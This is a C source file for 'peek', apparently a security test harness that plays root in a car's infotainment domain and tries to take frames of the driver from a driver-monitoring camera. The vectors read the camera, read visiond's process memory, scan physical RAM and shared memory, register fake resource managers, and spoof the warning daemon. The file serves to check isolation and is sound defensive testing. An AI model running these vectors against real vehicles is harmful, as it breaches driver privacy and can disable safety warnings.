/*
 * peek: what root inside the infotainment domain tries, to get the driver's
 * face. Run it as `on -T ivi_t peek` on the secure image (expect DENIED) and
 * as plain root on the naive image (expect LEAKED). Same binary, same code.
 *
 * Frames are recognised by the structure of the canary row (dms.h), never by a
 * literal marker, so a hit always means real frame bytes were read.
 *
 * Output: one line per vector  "ATTACK <name> <DENIED|LEAKED|TAMPERED|ALLOWED|NONE> <detail>"
 * and a summary line. Exit status 0 always (the harness judges the lines).
 *
 * SPDX-License-Identifier: Apache-2.0
 */
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <spawn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/neutrino.h>
#include <sys/procfs.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/iofunc.h>
#include <sys/dispatch.h>
#include <secpol/secpol.h>
#include "../common/dms.h"

static int n_denied, n_leaked, n_tampered, n_allowed;
static int show_art = 1;

static void result(const char *name, const char *res, const char *fmt, ...)
    __attribute__((format(printf, 3, 4)));
#include <stdarg.h>
static const char *line_prefix = "ATTACK"; /* "LAB" for the shm experiments (not counted) */
static void result(const char *name, const char *res, const char *fmt, ...)
{
    char d[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(d, sizeof d, fmt, ap);
    va_end(ap);
    printf("%s %-16s %-8s %s\n", line_prefix, name, res, d);
    fflush(stdout);
    if (!strcmp(res, "DENIED")) n_denied++;
    else if (!strcmp(res, "LEAKED")) n_leaked++;
    else if (!strcmp(res, "TAMPERED")) n_tampered++;
    else if (!strcmp(res, "ALLOWED")) n_allowed++;
}

/* find a canary run; returns offset of row 0 or -1 */
static long find_canary(const uint8_t *b, size_t n)
{
    int run = 0;
    for (size_t i = 0; i + 1 < n; i++) {
        if ((b[i] + DMS_CANARY_STEP) % DMS_CANARY_MOD == b[i + 1]) {
            if (++run >= DMS_CANARY_RUN - 1) return (long)(i + 2 - DMS_CANARY_RUN);
        } else run = 0;
    }
    return -1;
}

/* faster variant for big scans: probe every 32nd byte, expand on a hit */
static long find_canary_sparse(const uint8_t *b, size_t n)
{
    for (size_t i = 0; i + 1 < n; i += 32) {
        if ((b[i] + DMS_CANARY_STEP) % DMS_CANARY_MOD != b[i + 1]) continue;
        size_t s = i > 64 ? i - 64 : 0, e = i + 128 < n ? i + 128 : n;
        long r = find_canary(b + s, e - s);
        if (r >= 0) return (long)s + r;
    }
    return -1;
}

static void ascii_art(const uint8_t *row0, size_t avail)
{
    static const char ramp[] = " .:-=+*#%@";
    if (!show_art || avail < (size_t)DMS_W * DMS_H) return;
    printf("        +----------------------------------------+\n");
    for (int y = 4; y < DMS_H; y += 8) {
        printf("        |");
        for (int x = 0; x < DMS_W; x += 4) {
            int v = row0[y * DMS_W + x];
            putchar(ramp[v * 9 / 255]);
        }
        printf("|\n");
    }
    printf("        +----------------------------------------+\n");
}

static pid_t pid_of(const char *name)
{
    DIR *d = opendir("/proc");
    struct dirent *e;
    pid_t found = -1;
    if (!d) return -1;
    while ((e = readdir(d))) {
        char p[64], exe[256];
        if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
        snprintf(p, sizeof p, "/proc/%s/exefile", e->d_name);
        int fd = open(p, O_RDONLY);
        if (fd < 0) continue;
        ssize_t r = read(fd, exe, sizeof exe - 1);
        close(fd);
        if (r <= 0) continue;
        exe[r] = 0;
        const char *base = strrchr(exe, '/');
        base = base ? base + 1 : exe;
        if (!strcmp(base, name)) { found = atoi(e->d_name); break; }
    }
    closedir(d);
    return found;
}

/* --- vectors ------------------------------------------------------------ */

static void a_cam_read(void)
{
    static uint8_t f[DMS_FRAME_BYTES];
    int fd = open(DMS_CAM_PATH, O_RDONLY);
    if (fd < 0) { result("cam_open", "DENIED", "open(%s): %s", DMS_CAM_PATH, strerror(errno)); return; }
    ssize_t r = read(fd, f, sizeof f);
    close(fd);
    if (r != (ssize_t)sizeof f) { result("cam_open", "DENIED", "opened but read: %s", strerror(errno)); return; }
    long off = find_canary(f, sizeof f);
    if (off >= 0) {
        result("cam_open", "LEAKED", "read a %dx%d frame of the driver from %s", DMS_W, DMS_H, DMS_CAM_PATH);
        ascii_art(f + off, sizeof f - off);
    } else result("cam_open", "LEAKED", "read %zd bytes from the camera", r);
}

static void a_cam_control(void)
{
    int fd = open(DMS_CAMCTL_PATH, O_WRONLY);
    if (fd < 0) { result("cam_control", "DENIED", "open(%s): %s", DMS_CAMCTL_PATH, strerror(errno)); return; }
    const char *c = "fault freeze";
    ssize_t r = write(fd, c, strlen(c));
    if (r > 0) { usleep(300000); (void)!write(fd, "fault none", 10); }
    close(fd);
    if (r > 0) result("cam_control", "TAMPERED", "froze the camera feed for 0.3 s");
    else result("cam_control", "DENIED", "write: %s", strerror(errno));
}

static void a_proc_as(pid_t vpid)
{
    char p[64];
    snprintf(p, sizeof p, "/proc/%d/as", vpid);
    int fd = open(p, O_RDONLY);
    if (fd < 0) { result("proc_as_read", "DENIED", "open(%s): %s", p, strerror(errno)); return; }
    int n = 0;
    if (devctl(fd, DCMD_PROC_MAPINFO, NULL, 0, &n) != EOK || n <= 0) n = 0;
    procfs_mapinfo *m = n ? calloc((size_t)n, sizeof *m) : NULL;
    if (m && devctl(fd, DCMD_PROC_MAPINFO, m, (int)(n * sizeof *m), &n) != EOK) n = 0;
    size_t scanned = 0;
    for (int i = 0; i < n; i++) {
        if (m[i].size > 64 * 1024 * 1024) continue;
        uint8_t *buf = malloc(m[i].size);
        if (!buf) continue;
        ssize_t r = pread(fd, buf, m[i].size, (off_t)m[i].vaddr);
        if (r > 0) {
            scanned += (size_t)r;
            long off = find_canary(buf, (size_t)r);
            if (off >= 0) {
                result("proc_as_read", "LEAKED", "found a frame in visiond memory at 0x%lx",
                       (unsigned long)(m[i].vaddr + off));
                ascii_art(buf + off, (size_t)r - off);
                free(buf); free(m); close(fd);
                return;
            }
        }
        free(buf);
    }
    free(m);
    close(fd);
    result("proc_as_read", "ALLOWED", "opened %s, scanned %zu bytes, no frame found", p, scanned);
}

static void a_proc_debug(pid_t vpid)
{
    char p[64];
    snprintf(p, sizeof p, "/proc/%d/as", vpid);
    int fd = open(p, O_RDWR);
    if (fd < 0) { result("proc_debug", "DENIED", "open(%s, O_RDWR): %s", p, strerror(errno)); return; }
    int e = devctl(fd, DCMD_PROC_STOP, NULL, 0, NULL);
    if (e == EOK) {
        devctl(fd, DCMD_PROC_RUN, NULL, 0, NULL);
        result("proc_debug", "TAMPERED", "stopped and resumed visiond like a debugger");
    } else result("proc_debug", "TAMPERED", "opened visiond for writing (stop: %s)", strerror(e));
    close(fd);
}

static void a_signal(const char *name, pid_t pid)
{
    char nm[32];
    snprintf(nm, sizeof nm, "signal_%s", name);
    if (pid <= 0) { result(nm, "NONE", "pid unknown"); return; }
    if (kill(pid, 0) == 0) result(nm, "TAMPERED", "may signal %s (pid %d): could kill it", name, pid);
    else result(nm, "DENIED", "kill(%d, 0): %s", pid, strerror(errno));
}

static void a_phys_scan(unsigned long mb)
{
    const size_t win = 1 << 20;
    void *p = mmap_device_memory(NULL, win, PROT_READ | PROT_NOCACHE, 0, 0x100000);
    if (p == MAP_FAILED) { result("phys_mem_scan", "DENIED", "mmap_device_memory: %s", strerror(errno)); return; }
    munmap_device_memory(p, win);
    for (unsigned long a = 1; a < mb; a++) {
        p = mmap_device_memory(NULL, win, PROT_READ | PROT_NOCACHE, 0, (uint64_t)a << 20);
        if (p == MAP_FAILED) continue;
        long off = find_canary_sparse(p, win);
        if (off >= 0) {
            result("phys_mem_scan", "LEAKED", "found frame bytes in physical RAM at 0x%lx",
                   (a << 20) + (unsigned long)off);
            munmap_device_memory(p, win);
            return;
        }
        munmap_device_memory(p, win);
    }
    result("phys_mem_scan", "ALLOWED", "mapped physical RAM (%lu MB), no frame found", mb);
}

static void a_setuid(pid_t vpid, uid_t vuid)
{
    pid_t c = fork();
    if (c == 0) {
        if (setuid(vuid) != 0) { printf("X %s\n", strerror(errno)); _exit(1); }
        char p[64];
        snprintf(p, sizeof p, "/proc/%d/as", vpid);
        int fd = open(p, O_RDONLY);
        _exit(fd >= 0 ? 2 : 3);
    }
    int st = 0;
    waitpid(c, &st, 0);
    int code = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
    if (code == 1) result("setuid_vision", "DENIED", "setuid(%d) refused", (int)vuid);
    else if (code == 2) result("setuid_vision", "LEAKED", "became uid %d and opened visiond memory", (int)vuid);
    else result("setuid_vision", "TAMPERED", "became uid %d (memory open refused)", (int)vuid);
}

static void a_spawn_as(const char *self, const char *type)
{
    char nm[32];
    snprintf(nm, sizeof nm, "spawn_as_%s", type);
    posix_spawnattr_t at;
    posix_spawnattr_init(&at);
    if (secpol_posix_spawnattr_settypeid(NULL, &at, type, SECPOL_TYPE_NAME) != 0) {
        result(nm, "DENIED", "settypeid(%s): %s", type, strerror(errno));
        return;
    }
    char *argv[] = { (char *)self, "--only", "cam_open", "--quiet", NULL };
    pid_t c;
    int e = posix_spawn(&c, self, NULL, &at, argv, NULL);
    if (e != 0) { result(nm, "DENIED", "posix_spawn as %s: %s", type, strerror(e)); return; }
    int st = 0;
    waitpid(c, &st, 0);
    int code = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
    if (code == 10) result(nm, "LEAKED", "child of type %s read the camera", type);
    else result(nm, "DENIED", "child ran as %s but could not read the camera", type);
}

static int hijack_read(resmgr_context_t *c, io_read_t *m, RESMGR_OCB_T *o) { (void)c; (void)m; (void)o; return EIO; }

static void a_hijack(const char *nm, const char *path)
{
    dispatch_t *d = dispatch_create();
    if (!d) { result(nm, "DENIED", "dispatch_create: %s", strerror(errno)); return; }
    static resmgr_connect_funcs_t cf;
    static resmgr_io_funcs_t iof;
    static iofunc_attr_t at;
    iofunc_func_init(_RESMGR_CONNECT_NFUNCS, &cf, _RESMGR_IO_NFUNCS, &iof);
    iof.read = hijack_read;
    iofunc_attr_init(&at, S_IFCHR | 0666, NULL, NULL);
    int id = resmgr_attach(d, NULL, path, _FTYPE_ANY, _RESMGR_FLAG_BEFORE, &cf, &iof, &at);
    if (id == -1) result(nm, "DENIED", "resmgr_attach(%s): %s", path, strerror(errno));
    else { resmgr_detach(d, id, 0); result(nm, "TAMPERED", "registered a fake %s in front of the real one", path); }
    dispatch_destroy(d);
}

static void a_warn_spoof(void)
{
    int fd = open(DMS_WARN_PATH, O_WRONLY);
    if (fd < 0) { result("warn_spoof", "DENIED", "open(%s): %s", DMS_WARN_PATH, strerror(errno)); return; }
    uint8_t b = DMS_OK;
    ssize_t r = write(fd, &b, 1);
    close(fd);
    if (r == 1) result("warn_spoof", "TAMPERED", "told warnd the driver is OK");
    else result("warn_spoof", "DENIED", "write: %s", strerror(errno));
}

static void a_status(void)
{
    char b[64] = {0};
    int fd = open(DMS_STATUS_PATH, O_RDONLY);
    if (fd < 0) { result("status_read", "DENIED", "open(%s): %s (positive control FAILED)", DMS_STATUS_PATH, strerror(errno)); return; }
    ssize_t r = read(fd, b, sizeof b - 1);
    close(fd);
    if (r > 0) b[strcspn(b, "\n")] = 0;
    result("status_read", "ALLOWED", "positive control: infotainment may read \"%s\"", b);
}

/* walk /dev/shmem (recursively: a chrooted process's shm_open lands in a
   subdirectory) and look for frame bytes in anything readable */
static int shm_walk(const char *dir, int depth, int *objs, int *opened, char *hit, size_t hitlen)
{
    DIR *d = opendir(dir);
    struct dirent *e;
    if (!d) return 0;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        char p[512];
        snprintf(p, sizeof p, "%s/%s", dir, e->d_name);
        struct stat st;
        if (stat(p, &st) != 0) continue;
        if (S_ISDIR(st.st_mode)) {
            if (depth < 6 && shm_walk(p, depth + 1, objs, opened, hit, hitlen)) { closedir(d); return 1; }
            continue;
        }
        (*objs)++;
        int fd = open(p, O_RDONLY);
        if (fd < 0) continue;
        (*opened)++;
        if (fstat(fd, &st) == 0 && st.st_size > 0 && st.st_size < 64 << 20) {
            /* map it, as an attacker would (shared memory objects need not support read()) */
            int found = 0;
            void *m = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_SHARED, fd, 0);
            if (m != MAP_FAILED) {
                found = find_canary(m, (size_t)st.st_size) >= 0;
                munmap(m, (size_t)st.st_size);
            } else {
                uint8_t *b = malloc((size_t)st.st_size);
                ssize_t r = b ? read(fd, b, (size_t)st.st_size) : -1;
                found = r > 0 && find_canary(b, (size_t)r) >= 0;
                free(b);
            }
            if (found) { snprintf(hit, hitlen, "%s", p); close(fd); closedir(d); return 1; }
        }
        close(fd);
    }
    closedir(d);
    return 0;
}

static void a_shmem(const char *name)
{
    int objs = 0, opened = 0;
    char hit[512];
    if (shm_walk("/dev/shmem", 0, &objs, &opened, hit, sizeof hit))
        result(name, "LEAKED", "frame bytes in %s", hit);
    else
        result(name, "NONE", "%d shared objects, %d readable (mapped or read), no frame bytes", objs, opened);
}

int main(int argc, char **argv)
{
    const char *only = NULL;
    unsigned long phys_mb = 0;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--only") && i + 1 < argc) only = argv[++i];
        else if (!strcmp(argv[i], "--quiet")) show_art = 0;
        else if (!strcmp(argv[i], "--phys-mb") && i + 1 < argc) phys_mb = strtoul(argv[++i], 0, 0);
        else if (!strcmp(argv[i], "--pidof") && i + 1 < argc) { printf("%d\n", pid_of(argv[++i])); return 0; }
    }
    if (only && !strcmp(only, "cam_open")) { /* used by the spawn_as_* vectors */
        int fd = open(DMS_CAM_PATH, O_RDONLY);
        static uint8_t f[DMS_FRAME_BYTES];
        if (fd >= 0 && read(fd, f, sizeof f) == (ssize_t)sizeof f && find_canary(f, sizeof f) >= 0) return 10;
        return 11;
    }

    if (only && !strncmp(only, "lab_", 4)) { line_prefix = "LAB"; a_shmem(only); return 0; } /* shm experiments */
    if (only && !strncmp(only, "shmem", 5)) { a_shmem(only); return 0; } /* e.g. --only shmem_after_exfil */

    printf("PEEK: uid=%d type=%u — trying to get the driver's face out of the vision domain\n",
           getuid(), secpol_type_id());
    pid_t vpid = pid_of("visiond"), wpid = pid_of("warnd"), cpid = pid_of("camd");
    for (int i = 1; i < argc; i++) { /* pids from the harness, if /proc is closed to us */
        if (!strcmp(argv[i], "-v") && i + 1 < argc) vpid = atoi(argv[++i]);
        else if (!strcmp(argv[i], "-w") && i + 1 < argc) wpid = atoi(argv[++i]);
        else if (!strcmp(argv[i], "-c") && i + 1 < argc) cpid = atoi(argv[++i]);
    }
    printf("PEEK: visiond=%d warnd=%d camd=%d\n", vpid, wpid, cpid);
    fflush(stdout);

    if (phys_mb) a_phys_scan(phys_mb); /* first: before this process holds any frame itself */
    a_status();
    a_cam_read();
    a_cam_control();
    if (vpid > 0) { a_proc_as(vpid); a_proc_debug(vpid); }
    else { result("proc_as_read", "NONE", "visiond pid unknown"); }
    a_signal("visiond", vpid);
    a_signal("warnd", wpid);
    a_signal("camd", cpid);
    a_setuid(vpid, 102);
    a_spawn_as(argv[0], "vision_t");
    a_spawn_as(argv[0], "cam_t");
    a_hijack("hijack_cam", DMS_CAM_PATH);
    a_hijack("hijack_warn", DMS_WARN_PATH);
    a_warn_spoof();
    a_shmem("shmem_scan");

    printf("PEEK SUMMARY leaked=%d tampered=%d denied=%d allowed=%d\n",
           n_leaked, n_tampered, n_denied, n_allowed);
    fflush(stdout);
    return 0;
}
